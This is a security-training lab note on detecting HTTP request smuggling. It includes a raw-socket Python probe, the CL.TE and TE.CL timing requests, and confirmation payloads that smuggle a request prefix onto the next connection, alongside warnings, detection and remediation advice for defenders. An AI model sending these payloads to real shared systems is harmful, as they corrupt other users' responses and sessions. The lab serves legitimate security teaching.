# Lab: Request Smuggling Detection

Measure the CL.TE and TE.CL timing signatures with a raw-socket probe, on targets where a desynchronised connection can only harm you.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

> [!danger] Read this before you send a single byte
> Request smuggling is **not** a read-only test. A successful probe leaves a partial request buffered
> on a connection that a front-end proxy will reuse for **somebody else**. The next visitor's request
> gets your leftover bytes prepended to it. In practice that means other users receive corrupted
> responses, get logged out, see another person's data, or have their request routed somewhere they
> never asked for — and you have no way to undo it or to know who it hit.
>
> **Never run this against production. Never run it against a third party. Never run it against a
> bug-bounty target without written permission that names request smuggling explicitly.** A live-site
> smuggling probe is one of the very few web tests that can cause a user-visible outage from a single
> request, and it has ended engagements and bounty accounts.
>
> The only acceptable targets are: **PortSwigger Web Security Academy labs**, which are single-tenant
> instances provisioned to you for exactly this purpose, or **a multi-tier stack you built yourself
> and are the only user of**. This lab uses both, and nothing else.

**Module:** HTTP-Desync-and-Caching · **Target:** PortSwigger Academy lab or a self-hosted proxy/origin pair · **Difficulty:** Advanced · **Time:** ~90 min · **OWASP:** A05:2021

> [!note] No captured desync in this note
> No smuggling probe was executed against any Academy lab or third-party host from the authoring
> machine. The request templates and expected behaviour below are quoted from **PortSwigger's Web
> Security Academy documentation**; treat the timing figures for a *vulnerable* target as illustrative
> and confirm them on your own instance. The one block of **real captured output** is the harness
> self-test in Step 2, which ran against local stub listeners on 127.0.0.1 and demonstrates only that
> the tool measures correctly.

## Objective

Build and validate a raw-socket timing probe, then use it to classify a front-end/back-end pair as
CL.TE-vulnerable, TE.CL-vulnerable, or neither — and confirm any positive with a differential-response
test rather than trusting the clock alone.

The deeper objective is procedural: smuggling detection is the clearest case in web testing of a
technique whose *safety* depends on the order you run things in.

## Prerequisites

- Python 3 (installed here) for the probe. `curl` **cannot** do this job: it rewrites `Content-Length` to match the body it sends and refuses to emit a deliberately inconsistent framing pair. Any HTTP client that "helpfully" normalises headers is useless for smuggling.
- A PortSwigger Web Security Academy account (free) for the sanctioned targets.
- Understanding of chunked transfer encoding, terminal `0\r\n\r\n` chunk included — see [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/HTTP-Request-Smuggling|HTTP Request Smuggling]].
- Read [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/Detecting-Request-Smuggling|Detecting Request Smuggling]] for the theory this lab operationalises.

> [!info] Burp Suite is not installed on the authoring host
> The reference tool for this work is Burp's **HTTP Request Smuggler** extension by James Kettle, which
> automates the probe matrix and, importantly, handles connection reuse and HTTP/2 downgrade correctly.
> It is not available here, so this lab uses a purpose-written Python probe. If you have Burp, use the
> extension — it is safer than hand-rolled tooling because it manages connection state for you. See
> [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/Request-Smuggling-Tooling|Request Smuggling Tooling]].

## Environment Setup

### Option A — PortSwigger Web Security Academy (recommended)

Academy labs are provisioned per-user and are the only third-party systems on which this test is
sanctioned. Sign in, open a lab from the HTTP request smuggling topic, and use the `*.web-security-academy.net`
hostname it issues you. Labs are HTTPS on port 443, so the probe below needs `--tls --port 443`.

No setup, no cleanup, no collateral damage: when you close the lab the instance is destroyed.

### Option B — a two-tier stack you own

To watch a desync on infrastructure you control, put a front-end proxy in front of an origin server on
an isolated Docker network:

```bash
docker network create --internal desync-lab
docker run -d --name origin  --network desync-lab   my/origin-app
docker run -d --name frontend --network desync-lab -p 127.0.0.1:8081:80 my/frontend-proxy
```

Note the host binding: **8081, because port 8080 was already occupied on the authoring host** — the
same collision that forced DVWA onto 8081 elsewhere in this course. Check first:

```bash
ss -ltnp | grep -E ':(8080|8081)\s' || echo "8080 and 8081 free"
```

> [!caution] Do not expect a specific proxy/origin pair to be vulnerable
> Whether a combination desynchronises depends on exact versions and configuration, and the well-known
> vulnerable pairings have been patched. Build this tier to practise **measurement and confirmation**,
> and treat a negative as the expected result. Never publish "proxy X plus origin Y is vulnerable"
> without verifying those exact versions against the vendors' advisories and NVD — unverified pairing
> claims are how smuggling folklore spreads.

Confirm the front end is reachable and note the baseline response time before probing:

```bash
curl -s -o /dev/null -w 'baseline %{time_total}s status=%{http_code}\n' http://127.0.0.1:8081/
```

## Walkthrough

### Step 1 — the two probes, and the order they must run in

PortSwigger's documented **CL.TE timing test** is, verbatim:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

Their explanation: "If the front-end server uses the `Content-Length` header, it will forward only part
of this request, omitting the `X`. The back-end server uses the `Transfer-Encoding` header, processes
the first chunk, and then waits for the next chunk to arrive. This will cause an observable time delay."

The documented **TE.CL timing test**, verbatim:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

"If the front-end server uses the `Transfer-Encoding` header, it will forward only part of this
request, omitting the `X`. The back-end server uses the `Content-Length` header, expects more content
in the message body, and waits for the remaining content to arrive. This will cause an observable time
delay."

> [!important] Run CL.TE first. Always.
> PortSwigger states it plainly: "The timing-based test for TE.CL vulnerabilities will potentially
> disrupt other application users if the application is vulnerable to the CL.TE variant of the
> vulnerability. So to be stealthy and minimize disruption, you should use the CL.TE test first and
> continue to the TE.CL test only if the first test is unsuccessful."
>
> This is the single operational rule that separates a professional smuggling test from an incident.
> A CL.TE-positive result means you must **stop** — you already have your finding, and the TE.CL probe
> would now be the thing that breaks other people's sessions.

Both probes must go out byte-for-byte. That rules out `curl`, HTTPie, and every HTTP library that
computes framing headers for you; the bodies are deliberately inconsistent with their own headers, and
a well-behaved client will "fix" them.

### Step 2 — the probe, and proof that it measures correctly

`smugprobe.py` opens a socket, writes the exact bytes, and records the wall-clock time until the first
response byte arrives, or until the socket times out:

```python
CLTE = (
    "POST {path} HTTP/1.1\r\n"
    "Host: {host}\r\n"
    "Transfer-Encoding: chunked\r\n"
    "Content-Length: 4\r\n"
    "Connection: close\r\n"
    "\r\n"
    "1\r\n"
    "A\r\n"
    "X"
)

TECL = (
    "POST {path} HTTP/1.1\r\n"
    "Host: {host}\r\n"
    "Transfer-Encoding: chunked\r\n"
    "Content-Length: 6\r\n"
    "Connection: close\r\n"
    "\r\n"
    "0\r\n"
    "\r\n"
    "X"
)
```

```python
def probe(host, port, path, kind, tls, timeout):
    raw = TEMPLATES[kind].format(host=host, path=path).encode()
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        s = ssl.create_default_context().wrap_socket(s, server_hostname=host)
    start = time.monotonic()
    try:
        s.sendall(raw)
        first = s.recv(4096)                     # blocks until the first byte or the timeout
        return time.monotonic() - start, first.split(b"\r\n", 1)[0].decode(errors="replace")
    except socket.timeout:
        return time.monotonic() - start, "<timeout>"
    finally:
        s.close()
```

A third template, `BASELINE`, sends a well-formed `Content-Length: 0` POST — the control row.

The `Connection: close` header is a deliberate **safety measure**: it asks the front end not to keep
this connection in its reuse pool. It is not a guarantee — a proxy may ignore it — which is why target
selection, not header hygiene, is what keeps this test safe.

Before pointing it anywhere, verify the harness measures what you think it does. Two stub listeners on
loopback, one instant and one stalling six seconds. **Real output captured on the authoring host:**

```text
### against a well-behaved listener (no desync)
baseline  n=2 min=0.00s median=0.00s max=0.00s last=HTTP/1.1 200 OK
clte      n=2 min=0.00s median=0.00s max=0.00s last=HTTP/1.1 200 OK
tecl      n=2 min=0.00s median=0.00s max=0.00s last=HTTP/1.1 200 OK

### against a listener that stalls (what a desync looks like)
baseline  n=1 min=6.00s median=6.00s max=6.00s last=HTTP/1.1 200 OK
clte      n=1 min=6.00s median=6.00s max=6.00s last=HTTP/1.1 200 OK
tecl      n=1 min=6.00s median=6.00s max=6.00s last=HTTP/1.1 200 OK
```

That is a **harness self-test, not a smuggling result** — the stubs have no front end and cannot
desynchronise. It establishes that the tool reports sub-10 ms timings when nothing stalls and a faithful
multi-second reading when something does. Note that the stalling listener delays *all three* probes
equally: **a delay on the baseline row too means the target is slow, not desynchronised.** That is why
the baseline exists and why a single-shot timing test is worthless.

### Step 3 — run the matrix against a sanctioned target

```bash
python3 smugprobe.py 0a1b2c3d4e5f.web-security-academy.net --tls --port 443 --path / --repeat 5
```

Interpret only the *differential*:

| Baseline | CL.TE probe | TE.CL probe | Reading |
| --- | --- | --- | --- |
| fast | fast | fast | No timing evidence of desync |
| fast | **stalls to timeout** | not run | CL.TE candidate — **stop and confirm** |
| fast | fast | **stalls to timeout** | TE.CL candidate — confirm |
| slow | slow | slow | Target is slow; probes are inconclusive |

Illustrative shape of a CL.TE-positive run (not captured — verify on your own lab):

```text
baseline  n=5 min=0.09s median=0.11s max=0.14s last=HTTP/1.1 200 OK
clte      n=5 min=9.98s median=10.00s max=10.02s last=<timeout>
```

Five repetitions matter. Jitter, cold caches and autoscaling all produce single slow requests; a desync
produces a delay that is consistent and pins to the socket timeout rather than to plausible application
latency.

### Step 4 — confirm with differential responses

Timing is an indicator. The confirmation is a **response you caused to appear on a request you did not
make**. PortSwigger's documented CL.TE confirmation request, verbatim:

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: x
```

and the TE.CL form, verbatim:

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

7c
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0


```

Send the attack request, then a **normal** request on the same connection. If the second request
returns `404` for a path that exists, the smuggled prefix was prepended to it and the vulnerability is
confirmed.

> [!danger] This is the step that hurts people
> The "normal" follow-up request is the victim's request. On an Academy lab, that victim is you. On any
> shared system it is a real user, and the corrupted response is delivered to them, not to you. There
> is no safe way to run Step 4 outside a single-tenant instance you control — which is the whole reason
> Steps 1 to 3 are ordered the way they are.

## Expected Result

> [!success] Concrete proof
> - A harness self-test showing sub-10 ms timings against a responsive listener and a faithful multi-second reading against a stalling one.
> - A probe matrix with **baseline, CL.TE and TE.CL rows over at least five repetitions**, baseline fast and at most one variant stalling.
> - For a positive: a differential-response confirmation where a follow-up request to a valid path returns `404`.
>
> A report claiming smuggling on timing alone is not finished. The `404` landing on someone else's
> request — yours, on a lab — is the finding.

## Detection

From the defender's side, a smuggling probe is unusually visible **if** the front end and back end logs
are ever compared:

- **Header contradictions at the edge.** Any request carrying both `Content-Length` and `Transfer-Encoding` should be logged and rejected. RFC 9112 requires that `Transfer-Encoding` wins and that the message be treated as unrecoverable if the framing is ambiguous; a proxy that accepts both silently is the precondition for the whole attack class.
- **Front-end/back-end request-count divergence.** Over any window the two tiers should have handled the same number of requests. Smuggling makes the counts disagree — the clearest signal available.
- **Truncated or stalled requests.** Headers arrived, the declared body never completed, the read timed out: exactly what the timing probes produce.
- **Orphaned request lines in back-end logs.** A back end logging a `GET /404` with a stray `Foo: x` header the front end never sent is a confirmed desync, after the fact.
- **Sudden 400/404 clusters affecting unrelated users.** The user-visible symptom of an attack in progress, and the reason this test is dangerous.
Instrument this by giving every request a front-end-generated correlation id and asserting the back end
sees exactly one request per id. That single control turns an invisible attack into an alertable one.

## Remediation

- **Terminate at one framing authority.** Use HTTP/2 end to end between front end and back end; its binary framing has no length ambiguity, so the classic CL.TE/TE.CL confusion cannot arise. Beware downgrade: an HTTP/2 front end that rewrites to HTTP/1.1 for the back end reintroduces it — see [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/HTTP-2-Desync-Attacks|HTTP 2 Desync Attacks]].
- **Reject ambiguous messages outright.** Configure the front end to return `400` for any request carrying both `Content-Length` and `Transfer-Encoding`, and to reject non-standard chunk encodings and obfuscated header names.
- **Normalise, do not forward.** The front end should rebuild the downstream request from parsed values rather than relaying attacker-supplied header bytes.
- **Disable connection reuse to the back end** where throughput permits. No shared connection, no victim.
- **Keep both tiers patched and version-matched.** The bug lives in the *disagreement* between two parsers, so upgrading one tier alone can create the gap.
- **Verify with a CI regression test**: assert that contradictory framing headers return `400` at the edge.

## Cleanup

For Academy labs there is nothing to clean up — close the lab and the instance is destroyed.

For a self-hosted stack:

```bash
docker rm -f frontend origin
docker network rm desync-lab
rm -f /tmp/smug/smugprobe.py
```

If you probed a stack you own and got a positive, **restart both tiers** first. A desynchronised
connection persists in the keep-alive pool and will poison your own subsequent testing.

## Troubleshooting

| Symptom | Likely cause | Fix |
| --- | --- | --- |
| Every probe returns instantly with `400` | The front end correctly rejects ambiguous framing | That is a pass, not a tooling failure — record it as such |
| All three rows stall, baseline included | Target is slow, rate-limiting, or tarpitting | Compare against the `curl` baseline; the finding needs baseline-fast |
| `<no response>` on every probe | Connection reset, or TLS needed | Add `--tls --port 443`; check the host resolves |
| `curl` reproduces nothing | `curl` rewrote `Content-Length` to match the body | Expected. Only raw sockets can send these requests |
| Academy lab stops responding entirely | You desynchronised your own lab instance | Restart the lab from the Academy UI |

## References

- PortSwigger Web Security Academy — Finding HTTP request smuggling vulnerabilities (timing tests and the CL.TE-first warning quoted here): <https://portswigger.net/web-security/request-smuggling/finding>
- PortSwigger Web Security Academy — HTTP request smuggling (topic index and labs): <https://portswigger.net/web-security/request-smuggling>
- RFC 9112 — HTTP/1.1 message framing, `Transfer-Encoding` precedence: <https://www.rfc-editor.org/rfc/rfc9112>
- OWASP WSTG — Testing for HTTP Splitting/Smuggling: <https://owasp.org/www-project-web-security-testing-guide/>


## Related

- [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/Detecting-Request-Smuggling|Detecting Request Smuggling]] — the technique note this lab operationalises.
- [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/CL.TE-Request-Smuggling|CL.TE Request Smuggling]] — what to do once the CL.TE probe stalls.
- [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/TE.CL-Request-Smuggling|TE.CL Request Smuggling]] — the variant to test only after CL.TE comes back negative.
- [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/TE.TE-Request-Smuggling|TE.TE Request Smuggling]] — header-obfuscation variants when both simple probes fail.
- [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/HTTP-2-Desync-Attacks|HTTP 2 Desync Attacks]] — the downgrade path that survives an HTTP/2 front end.
- [[HTTP-Desync-and-Caching/HTTP-Request-Smuggling/Request-Smuggling-Tooling|Request Smuggling Tooling]] — Burp's HTTP Request Smuggler, the tool this lab substitutes for.
- [[Exam-Preparation/PortSwigger-Academy-Coverage-Map|PortSwigger Academy Coverage Map]] — which Academy labs cover each variant.
